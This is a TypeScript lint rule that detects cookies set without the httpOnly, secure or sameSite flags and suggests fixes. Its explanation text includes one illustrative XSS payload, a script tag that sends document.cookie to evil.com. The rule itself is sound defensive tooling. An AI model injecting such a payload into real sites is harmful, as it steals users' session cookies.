import type { NodePath } from "@babel/traverse";
import * as t from "@babel/types";
import { propertyName, type ScanContext } from "../context.js";
import { addProps, insertArgAfter } from "../fixes/edits.js";
import type { Rule, RuleReport } from "../types.js";
import { chainRoot, getProp, hasSpread, resolveObject } from "./api.js";

const FLAGS = [
  { name: "httpOnly", code: "httpOnly: true" },
  { name: "secure", code: "secure: true" },
  { name: "sameSite", code: `sameSite: "lax"` },
];

/** `res.cookie(...)`, also chained: `res.status(200).cookie(...)`. */
function isResponse(ctx: ScanContext, call: NodePath<t.CallExpression>): boolean {
  const root = chainRoot(call.node.callee);
  if (!root) return false;
  return /^_?res(ponse)?$/.test(root) || ctx.enclosingHandler(call)?.resName === root;
}

export const sl011: Rule = {
  id: "SL011",
  name: "insecure-cookie",
  severity: "warning",
  description: "Cookies need the httpOnly, secure and sameSite flags.",
  explanation: `### Cookie without security flags

**What is wrong:** \`res.cookie()\` is called without \`httpOnly\`, \`secure\` or \`sameSite\`.

**Why it is dangerous:** each flag closes one way to steal or abuse the cookie:

- \`httpOnly\`: JavaScript can't read it, so an XSS bug can't steal the session.
- \`secure\`: it is only sent over HTTPS, so nobody on the same Wi-Fi can read it.
- \`sameSite\`: it is not sent with cross-site POSTs, which stops most CSRF attacks.

**Example attack:** a comment containing \`<script>fetch("//evil.com?c=" + document.cookie)</script>\`
sends every reader's session cookie to the attacker.

**Fix:**

\`\`\`js
res.cookie("session", token, { httpOnly: true, secure: true, sameSite: "lax" });
\`\`\`

Cookies that your frontend must read (such as a CSRF token) can't be \`httpOnly\`, so names
containing "csrf" or "xsrf" are not asked for that flag. Chrome and Firefox accept \`secure\`
cookies on \`http://localhost\`; for other plain-HTTP setups use
\`secure: process.env.NODE_ENV === "production"\`.`,

  check(ctx) {
    const reports: RuleReport[] = [];
    for (const call of ctx.calls) {
      const callee = call.node.callee;
      if (!t.isMemberExpression(callee) || propertyName(callee) !== "cookie") continue;
      const [name, value, options] = call.node.arguments;
      if (!name || !value || t.isSpreadElement(name) || t.isSpreadElement(value)) continue;
      if (!isResponse(ctx, call)) continue;

      const obj = resolveObject(options, call.scope);
      if (options && (!obj || hasSpread(obj))) continue; // options we can't see
      const readable = /csrf|xsrf/i.test(ctx.text(name));
      const wanted = FLAGS.filter((f) => !(readable && f.name === "httpOnly"));
      const missing = wanted.filter((f) => !obj || !getProp(obj, f.name));

      if (missing.length === 0) {
        // Written as `false` on purpose: mention it, but don't overrule the developer.
        const off = wanted.filter((f) =>
          t.isBooleanLiteral(obj && getProp(obj, f.name)?.value, { value: false }),
        );
        if (off.length > 0)
          reports.push({
            node: call.node,
            severity: "info",
            message: `Cookie ${ctx.text(name)} turns off ${off.map((f) => f.name).join(" and ")}.`,
          });
        continue;
      }
      const code = missing.map((f) => f.code).join(", ");
      const edit = obj ? addProps(ctx, obj, code) : insertArgAfter(ctx, value, `{ ${code} }`);
      reports.push({
        node: call.node,
        message: `Cookie ${ctx.text(name)} is set without ${missing.map((f) => f.name).join(", ")}.`,
        ...(edit ? { fix: { title: `Add ${code}`, edits: [edit] } } : {}),
      });
    }
    return reports;
  },
};
